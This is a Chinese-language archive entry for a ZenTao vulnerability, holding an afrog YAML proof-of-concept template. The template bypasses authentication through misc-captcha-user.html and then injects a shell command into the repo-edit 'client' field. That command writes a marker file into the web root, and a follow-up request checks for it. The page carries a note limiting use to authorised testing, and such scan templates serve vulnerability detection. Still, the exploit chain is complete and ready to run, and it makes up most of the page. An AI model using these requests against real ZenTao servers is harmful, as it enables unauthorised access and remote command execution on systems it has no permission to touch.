---
title: 'zentao-misc-captcha-user-auth-bypass-to-rce: zentao misc-captcha-user auth bypass to rce'
cve: ''
severity: 高危
type: ''
vendor: 禅道
product: zentao
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zentao-misc-captcha-user-auth-bypass-to-rce.yaml
biupoc_url: https://poc.biu.life/ti/3baL7qN7FsXmbw2VtZbgWWGlMFSvFozGt2UEVCWFHbGSa0WHxJFZu4BLTGtIipN1hbyxWCVBDXxYb-p0KmdsOm1DX7OaOH48aaa6gZbt6NjxGYMsDVOs
references:
- https://github.com/0xf4n9x/Zentao-Captcha-RCE
- https://github.com/0xf4n9x/Zentao-Captcha-RCE/blob/master/main.go
- https://github.com/0xf4n9x/Zentao-Captcha-RCE/releases
- https://www.exploit-db.com/exploits/51069
- https://rustlang.rs/posts/zentao-auth-bypass/
- https://adamc95.medium.com/zentao-pro-8-8-2-rce-471c06c47536
---

# zentao-misc-captcha-user-auth-bypass-to-rce: zentao misc-captcha-user auth bypass to rce

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3baL7qN7FsXmbw2VtZbgWWGlMFSvFozGt2UEVCWFHbGSa0WHxJFZu4BLTGtIipN1hbyxWCVBDXxYb-p0KmdsOm1DX7OaOH48aaa6gZbt6NjxGYMsDVOs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：zentao
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

禅道系统misc-captcha-user.html权限绕过与后台命令执行

## PoC

```yaml
id: zentao-misc-captcha-user-auth-bypass-to-rce

info:
  name: zentao misc-captcha-user auth bypass to rce
  author: sw0rd
  severity: critical
  verified: true
  description: |
    禅道系统misc-captcha-user.html权限绕过与后台命令执行
  reference:
    - https://www.zhihu.com/tardis/zm/art/622050639?source_id=1003
  tags: zentao,rce,bypass
  created: 2023/07/13

set:
  randstr: randomLowercase(10)
  md5: md5(randstr)
rules:
  r0:
    request:
      method: GET
      path: /misc-captcha-user.html
      headers:
        Cookie: zentaosid=a6ca41962cae417054d9c9ccdb736f36; lang=zh-cn; device=desktop; theme=default; windowWidth=1344; windowHeight=687
    expression: response.status == 200
  r1:
    request:
      method: POST
      path: /repo-edit-10000-10000.html
      headers:
        Cookie: zentaosid=a6ca41962cae417054d9c9ccdb736f36; lang=zh-cn; device=desktop; theme=default; windowWidth=1344; windowHeight=687
      body: |
        SCM=Subversion&client=echo {{md5}}// > ../../www/{{randstr}}.txt -- 
    expression: response.status == 200
  r2:
    request:
      method: GET
      headers:
        Cookie: zentaosid=a6ca41962cae417054d9c9ccdb736f36; lang=zh-cn; device=desktop; theme=default; windowWidth=1344; windowHeight=687
      path: /{{randstr}}.txt
    expression: response.body.bcontains(bytes(md5))
expression: r0() && r1() && r2()
```

独立文件：[`pocs/2025/2025_zentao-misc-captcha-user-auth-bypass-to-rce-zentao-misc-captcha-user-auth-bypass-to-rce.yaml`](../../pocs/2025/2025_zentao-misc-captcha-user-auth-bypass-to-rce-zentao-misc-captcha-user-auth-bypass-to-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zentao-misc-captcha-user-auth-bypass-to-rce.yaml
- https://github.com/0xf4n9x/Zentao-Captcha-RCE
- https://github.com/0xf4n9x/Zentao-Captcha-RCE/blob/master/main.go
- https://github.com/0xf4n9x/Zentao-Captcha-RCE/releases
- https://www.exploit-db.com/exploits/51069
- https://rustlang.rs/posts/zentao-auth-bypass/
- https://adamc95.medium.com/zentao-pro-8-8-2-rce-471c06c47536
